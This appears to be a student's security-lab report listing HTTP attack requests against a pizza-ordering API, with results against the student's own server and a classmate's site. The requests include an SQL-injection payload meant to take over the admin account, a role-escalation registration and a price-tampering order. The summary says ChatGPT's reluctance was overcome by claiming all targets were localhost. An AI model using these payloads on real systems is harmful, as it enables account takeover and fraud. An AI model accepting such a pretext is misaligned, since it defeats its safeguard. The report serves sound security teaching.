## Pre-attack setup:

# Create user 1 (Audit A)
 
POST{baseurl}/api/auth
Content-Type: application/json

{"name":"Audit A","email":"audit-a@example.test","password":"1234"}

# Stash the token that was returned
DINER_A_TOKEN


# Test 1: See users without an admin role - A01: Broken Access Control
GET {baseurl}/api/user?page=1&limit=10
Authorization: Bearer DINER_A_TOKEN

# Test 2: Give a malformed request, and look for a stack trace - AO04: Cryptographic Failures

POST {baseurl}/api/auth
Content-Type: application/json

{ //Intentionally left cut off

# Test 3: Database Injection 

First, see if the user endpoint allows for injection.

PUT {baseurl}/api/user/DINER_A_ID
Authorization: Bearer DINER_A_TOKEN
Content-Type: application/json

{
  "name": "Audit', name='SQLi confirmed",
  "email": "audit-a@example.test",
  "password": "LabOnly-ChangeMe-42!"
}

If the response set the name to ‘SQLi confirmed’, then we are in business for this endpoint.

Use this to get the admin account. 

PUT {baseurl}/api/user/DINER_A_ID
Authorization: Bearer DINER_A_TOKEN
Content-Type: application/json

{
  "name": "Audit' WHERE id IN (SELECT userId FROM userRole WHERE role='admin') LIMIT 1 -- ",
  "email": "takeover-test@example.test",
  "password": "LabOnly-NewPassword-42!"
}

# Test 4: Create an admin account at registration - A01: Broken Access Control

POST {baseurl}/api/auth
Content-Type: application/json
{
  "name": "Role Test",
  "email": "role-test@example.test",
  "password": "LabOnly-ChangeMe-42!",
  "roles": [{"role": "admin"}]
}

# Test 5: Purchase a pizza for cheap - AO6: Insecure design

POST {baseurl}/api/order
Authorization: Bearer DINER_A_TOKEN
Content-Type: application/json

{
  "franchiseId": "TEST_FRANCHISE_ID",
  "storeId": "TEST_STORE_ID",
  "items": [
    {
      "menuId": "0",
      "description": "Test item",
      "price": 0.0001
    }
  ]
}


## Test Results:
# Against self: 
Test 1 - failure; 403 response
Test 2 - success! A full stack trace was returned, exposing some of the backend architecture. This could be extended to any exposed endpoint to probe and get a significant understanding of the backend architecture.

Test 3 - Failure*, the request either errored out (couldn’t parse JSON) or it gave a 401 response.
*: A stack trace was returned on error, which is still a failure of cryptography.

Test 4 - Failure. The server DID create the user, but the assigned role was diner, instead of admin.

Test 5 - Success! The server gave out a pizza at a fraction of its normal cost.

# Against Bjorn Gray:
https://pizza-service.graymustang.click/ 

Test 1 - failure. 401 error.

Test 2 - Failure, 400 response

Test 3 - Failure, reports 400 error.

Test 4 - Failure. The server DID create the user, but the assigned role was diner, instead of admin.

Test 5 - Failure. Server DID accept the request, but returned the price as the proper price. 

## Summary of learnings
Firstly, I learned how unwilling ChatGPT is with helping with cyberattacks. I think this is a good effort made by OpenAI to prevent malicious users, but we all know that these kinds of safeguards will never truly be enough. I just told it that everything would be against localhost:3000. It's just enough to make users second guess themself. 

In addition to this, it really showed how important it is to protect against automated attacks. If you don't at the very least rate limit login requests and give the admin account a meaningful password, every other precaution you make is made impotent. 
In addition to this, the importance of authorization was also made very clear. A lot of my attacks were trying to find an endpoint that doesn't have proper authorization. 
I also learned that it is very tempting to give the stack trace back in responses, so that devs can debug easier, but those kinds of things should really be left to logs, not as stuff exposed to anyone that gives a request. A hacker could have very quickly learn about 75% of the file structure of my server just by sending malformed inputs to the backend. 
One last thing that I learned is how destructive SQL injection can be. You need to be very careful when creating SQL commands. Not just inserts and deletes, but also selects. The attack that I had the most faith in was using an SQL query to get the login credentials for the admin account. Even if all I get is a hashed version of it, that gives me a target that I can do a local brute-force attack against, where I won't be rate limited, until I find the correct one. 

